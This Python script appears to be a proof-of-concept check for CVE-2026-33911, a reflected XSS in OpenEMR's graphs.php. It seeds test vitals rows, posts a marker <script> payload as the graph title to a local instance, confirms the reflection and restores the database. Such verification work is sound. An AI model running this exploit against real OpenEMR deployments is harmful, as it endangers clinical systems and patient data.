#!/usr/bin/env python3
"""
CVE-2026-33911 - OpenEMR < 8.0.0.3 reflected XSS via graphs.php title (confirm; snapshot/restore)

library/ajax/graphs.php puts POST `title` into $graph_build['title'] and emits it with
`echo json_encode($graph_build, JSON_UNESCAPED_SLASHES)` - WITHOUT JSON_HEX_TAG (so '<'/'>' are
not escaped) and WITHOUT an application/json Content-Type (defaults to text/html). A
<script> payload in `title` is therefore reflected verbatim in a text/html response (reflected
XSS) whenever the graph actually renders.

graphs.php requires the patients/med ACL and >= 2 data points, so this plants two throwaway
vitals rows for a patient (STEP-2 style), sets that patient active via ?pid=, POSTs a marked
<script> title, and confirms the payload is reflected verbatim as <script> in a non-JSON
response. The seeded vitals are rolled back (snapshot/restore). Nothing else is changed.

Routed to 8085 (8.0.0.0, < 8.0.0.3). Run as a clinical user (patients/med), e.g. admin.
"""
import argparse, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import db_snapshot as dbs
from _amender_lib import session_login, get_csrf

PAY = "<script>AMNDR33911XSS()</script>"
PID = 1001


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8085")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER[port]

    dbs.snapshot(port, ["form_vitals"])
    try:
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO form_vitals (date,pid,user,groupname,authorized,activity,pulse) VALUES "
            f"(DATE_SUB(NOW(),INTERVAL 2 DAY),{PID},'admin','Default',1,1,70),"
            f"(DATE_SUB(NOW(),INTERVAL 1 DAY),{PID},'admin','Default',1,1,72)"))
        sess = session_login(a.target, a.site, a.user, a.password)
        if sess is None:
            print("[-] login failed"); return 2
        tok = get_csrf(sess, a.target, a.site)
        r = sess.post(a.target + "/library/ajax/graphs.php",
                      params={"site": a.site, "pid": PID},
                      data={"csrf_token_form": tok, "table": "form_vitals", "name": "pulse",
                            "title": PAY}, timeout=30, verify=False)
        ct = r.headers.get("content-type", "")
        raw = PAY in r.text
        non_json = "application/json" not in ct.lower()
        print(f"[proof] POST graphs.php?pid={PID} name=pulse title=<script> -> http {r.status_code}, "
              f"content-type={ct!r}, len={len(r.text)}")
        print(f"        raw <script> reflected verbatim={raw}, served_as_non_json={non_json}")
        if raw:
            i = r.text.find("AMNDR"); print("        snippet:", r.text[max(0, i-30):i+40])
        if raw and non_json:
            print("[+] CVE-2026-33911 CONFIRMED - title reflected verbatim as <script> in a "
                  "text/html response (json_encode without JSON_HEX_TAG, no JSON content-type). "
                  "Reflected XSS. Seeded vitals rolled back.")
            return 0
        print("[-] not confirmed"); return 2
    finally:
        dbs.restore(port, ["form_vitals"])


if __name__ == "__main__":
    sys.exit(main())
